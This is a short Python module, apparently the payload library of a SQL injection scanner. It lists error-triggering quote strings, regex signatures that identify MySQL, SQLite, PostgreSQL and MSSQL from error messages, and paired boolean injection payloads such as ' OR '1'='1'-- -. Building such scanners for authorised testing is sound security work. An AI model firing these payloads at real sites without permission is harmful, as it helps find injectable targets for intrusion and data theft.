# ---------------------------------------------------------------------------
# Payload library
#
# Supported injection types:  error | boolean
# Supported DB engines:       mysql | sqlite | postgresql | mssql
# ---------------------------------------------------------------------------

# ── Error-based type ───────────────────────────────────────────────────────

# Strings that break SQL syntax when injected into a query

ERROR_PAYLOADS = ["'", '"', "')", '")', "';", '";', "\\"]

# Regex patterns that appear in error messages

ENGINE_SIGNATURES = {
    "mysql": [
        r"You have an error in your SQL syntax",
        r"MySQL server version",
        r"mysql_fetch_",
        r"valid MySQL result",
    ],
    "sqlite": [
        r"SQLite/JDBCDriver",
        r"SQLite\.Exception",
        r"System\.Data\.SQLite\.SQLiteException",
        r"unrecognized token",
        r"SQLite error",
        r"Call to a member function .* on boolean",
    ],
    "postgresql": [
        r"PostgreSQL.*ERROR",
        r"pg_query\(\)",
        r"valid PostgreSQL result",
    ],
    "mssql": [
        r"Microsoft SQL Native Client error",
        r"Unclosed quotation mark",
        r"SQLServer JDBC Driver",
    ],
}

# ── Boolean-based type ────────────────────────────────────────────────────

# Each tuple: (true_payload, false_payload)
# If the page responds differently to true vs false, parameter is injectable.
# Engine cannot be identified this way (returns "generic").

BOOLEAN_PAYLOADS = [
    ("' OR '1'='1'-- -", "' OR '1'='2'-- -"),
    ("' AND 1=1 -- ", "' AND 1=2 -- "),
    ("1 OR 1=1 -- ", "1 OR 1=2 -- "),
    ("1 AND 1=1 -- ", "1 AND 1=2 -- "),
    ("1 OR 1=1-- -", "1 OR 1=2-- -"),
    ("1 AND 1=1-- -", "1 AND 1=2-- -"),
]
